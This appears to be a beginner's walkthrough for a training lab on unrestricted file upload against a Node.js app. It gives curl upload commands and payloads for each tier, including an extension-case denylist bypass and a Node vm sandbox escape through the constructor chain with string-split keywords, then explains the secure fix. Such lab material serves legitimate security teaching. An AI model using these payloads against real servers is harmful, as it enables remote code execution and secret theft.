# Lab 12 — Unrestricted File Upload ("Snapline") · Full Walkthrough

> Beginner-friendly. Each tier is solvable; `impossible` is the secure reference with no bypass.
> The flag is `FLAG{...}` (per-instance random). Placeholders below read `FLAG{...}`.

---

## 1. The concept (in plain words)

Snapline is a "report automation" tool: you upload a little **report generator** and the server
**runs it** to build a report from the latest metrics. That sounds handy — until you realise the
file *you* upload is *code the server executes*. If the server runs whatever you hand it, you don't
need to find a bug in Snapline's own code — **your upload IS the bug**.

**Analogy:** imagine a print shop that will run any USB stick you bring in — not just print the
document, but *execute any program on it*. Hand them a stick that copies their safe combination, and
they'll happily run it. "Unrestricted file upload" is exactly this: the server accepts an
attacker-controlled file and then treats it as trusted/executable.

This class is one of the most dangerous on the web because a successful upload usually means
**Remote Code Execution (RCE)** — you run your own code on the server. Here the prize is the
server's secret `FLAG` environment variable, which any code the server runs can read via
`process.env.FLAG`.

## 2. The key technique

Every tier is beaten by getting the server to **execute a file you control** and having that file
**read `process.env.FLAG`**. What changes per tier is the *validation* standing in your way:

- **low** — nothing stops you. Upload a script; it runs.
- **medium** — an **extension blacklist**. Bypass it (the classic: change the case).
- **high** — **content inspection** + a **sandbox**. Bypass the text filter (build banned words
  from pieces) *and* escape the sandbox (reach the real `process` through a leaked object).
- **impossible** — the file is never executed, so there's nothing to exploit.

## 3. Setup

1. Launch Lab 12 in ZAP-LABS and open the lab URL. Sign in with **`demo` / `demo123`**.
2. You land on **Report studio**: a file-name box, a source box, and **Upload & run**. The response
   panel shows the HTTP status, whether the server `executed` your file, and the rendered output.
3. Terminal users: everything is a multipart upload to `POST /api/upload` (field name **`file`**).
   Log in first to get a session cookie:

   ```bash
   # save the base URL of your instance
   B="http://localhost:XXXXX"           # your lab URL
   # log in, keep the cookie jar
   curl -s -c jar -X POST "$B/api/login" \
     -H 'content-type: application/json' \
     --data '{"username":"demo","password":"demo123"}'
   ```

   Upload a file (here from a heredoc):

   ```bash
   printf 'process.env.FLAG' > report.js
   curl -s -b jar -F 'file=@report.js' "$B/api/upload"
   ```

A **benign** report looks like `data.metrics.reduce((a, b) => a + b, 0)` — it reads the provided
`data` and returns a number. We're going to hand it something less benign.

## 4. Low — no validation at all

**What's going on:** the server runs your upload with *full capability* — `process` and `require`
are in scope. The completion value of your script becomes the report output.

**Browser way:** in Report studio set the file name to `report.js`, put this in the source box:

```js
process.env.FLAG
```

Click **Upload & run**. The response `output` is the flag, and the FlagBanner lights up.

**Terminal way:**

```bash
printf 'process.env.FLAG' > report.js
curl -s -b jar -F 'file=@report.js' "$B/api/upload"
# {"ok":true,...,"executed":true,"output":"FLAG{...}"}
```

**What just happened:** the server evaluated your file as JavaScript in its own process. Because
nothing sandboxed it, `process.env.FLAG` read the server's secret straight out of memory. With full
`require` you could equally have run `require('child_process').execSync('id')` — this is full RCE.

**Lesson:** never execute an uploaded file. Ever.

## 5. Medium — extension blacklist (and why denylists leak)

**What's going on:** Snapline now refuses "executable" extensions — it blocks `.js`, `.mjs`,
`.cjs`, `.ts`, `.sh`. A plain `report.js` is rejected:

```bash
printf 'process.env.FLAG' > report.js
curl -s -b jar -F 'file=@report.js' "$B/api/upload"
# {"ok":false,"blocked":true,"message":"Blocked file type \".js\" ..."}
```

But the check compares the extension **without lower-casing it**, so it only matches lowercase
`js`. Upload the *same bytes* with a mixed-case extension and it sails through — and the runner still
executes it as a script.

**Browser way:** change the file name to `report.JS` (capital extension), keep the source
`process.env.FLAG`, **Upload & run**. Flag returned.

**Terminal way** (force the sent filename's case):

```bash
printf 'process.env.FLAG' > payload
curl -s -b jar -F 'file=@payload;filename=report.JS' "$B/api/upload"
# executed:true, output: FLAG{...}
```

Other bypasses that work against real-world denylists (worth knowing): a trailing dot/space
(`report.js.`), an unlisted-but-runnable extension, a double extension, or NULL-byte tricks on
older stacks. The takeaway is that a denylist has to anticipate *every* dangerous form — and it
never does.

**Lesson:** don't denylist bad extensions; **allowlist** the (few) good ones — and still don't
execute the file.

## 6. High — content inspection + a sandbox (bypass both)

**What's going on:** two defenses now stand together:

1. **Content inspection** — the server rejects any upload whose text contains a dangerous
   identifier as a substring: `process`, `require`, `constructor`, `global`, `child_process`,
   `eval`, `import`. So the obvious payloads are refused.
2. **Sandbox** — instead of full capability, your file runs in a locked-down `vm` context that only
   exposes benign helpers (`data`, `Math`, `Date`, `JSON`). No `process`, no `require`.

The naive escape is caught by the filter:

```bash
printf 'data.constructor.constructor("return process.env.FLAG")()' > p.txt
curl -s -b jar -F 'file=@p.txt' "$B/api/upload"
# {"ok":false,"blocked":true,"message":"... disallowed identifier (\"process\") ..."}
```

Two holes let you win:

- The content filter matches **literal substrings**. If the words `process` / `constructor` never
  appear intact, they aren't flagged — so **build them from pieces**: `'con'+'structor'`,
  `'pro'+'cess'`.
- The sandbox passes a **real host object** (`data`) into your context. A host object's
  `.constructor` is the *host's* `Object`, and `.constructor.constructor` is the *host's* `Function`.
  Call that `Function` and the code you create runs in the **host realm**, where `this` is the real
  global — so `this.process` is the actual `process`. This is the classic `vm` sandbox escape.

**The payload** (put it in the source box, or a `report.txt`):

```js
data['con'+'structor']['con'+'structor']('return this.pro'+'cess.env.FLAG')()
```

**Terminal way:**

```bash
cat > p.txt <<'EOF'
data['con'+'structor']['con'+'structor']('return this.pro'+'cess.env.FLAG')()
EOF
curl -s -b jar -F 'file=@p.txt' "$B/api/upload"
# executed:true, output: FLAG{...}
```

**What just happened:** `data['con'+'structor']` is `data.constructor` (host `Object`); the second
one is host `Function`; calling it with `'return this.process.env.FLAG'` builds a function *in the
host realm*; invoking it returns the flag. The string-splitting kept the banned words from ever
appearing literally, so the content filter never fired.

**Lesson:** a substring denylist is trivially bypassed by encoding/splitting, and a `vm` is **not** a
security boundary — especially once you leak a host object into it. Neither "clever filtering" nor
"a sandbox" makes executing untrusted uploads safe.

## 7. Impossible — the real fix

Set the tier to `impossible` and try any payload above: the response comes back with
`executed: false` and a summary like *"Stored … as an inert attachment — no code was executed."* No
payload can reach the flag, because **the upload is never run**.

What changed:

- Uploaded files are treated as **opaque data**. The server stores the bytes and, at most, *parses*
  them (e.g. as JSON) to render a report from a **fixed server-side template**. There is no code
  path that interprets the file as code.
- In a production version you'd also: **allowlist** the accepted types by real content sniffing,
  store uploads **outside** any executable or web-served directory, give them **random names**, and
  serve them back only with `Content-Disposition: attachment` + `X-Content-Type-Options: nosniff`.

The lesson in one line: **treat every uploaded file as untrusted data you will never execute or
interpret as code.** Validation is defense-in-depth; *not executing the upload* is the actual fix.

## 8. Glossary

- **Unrestricted file upload** — accepting an attacker-controlled file without adequately
  constraining what it is or what the server does with it.
- **RCE (Remote Code Execution)** — running your own code on someone else's server; the usual payoff
  of a successful malicious upload.
- **Webshell** — a script uploaded to a server that, when executed, gives the attacker a command
  interface. Our `process.env.FLAG` one-liner is a minimal webshell.
- **Extension blacklist / denylist** — blocking known-bad file extensions. Leaky: it must foresee
  every dangerous form. Prefer an **allowlist** of known-good types.
- **Content inspection** — examining a file's *bytes* (magic numbers, forbidden strings) to decide
  if it's allowed. Substring checks are bypassable by encoding/splitting.
- **Sandbox / `vm`** — an isolated execution context. Node's `vm` is **not** a security boundary;
  leaking any host object into it enables escape.
- **Sandbox escape (constructor chain)** — `obj.constructor.constructor` reaches a realm's `Function`
  constructor; if `obj` belongs to the host realm, you can build and run code with full host access.
- **Allowlist** — permit only an explicit set of safe values and reject everything else. The correct
  default for upload validation.
```
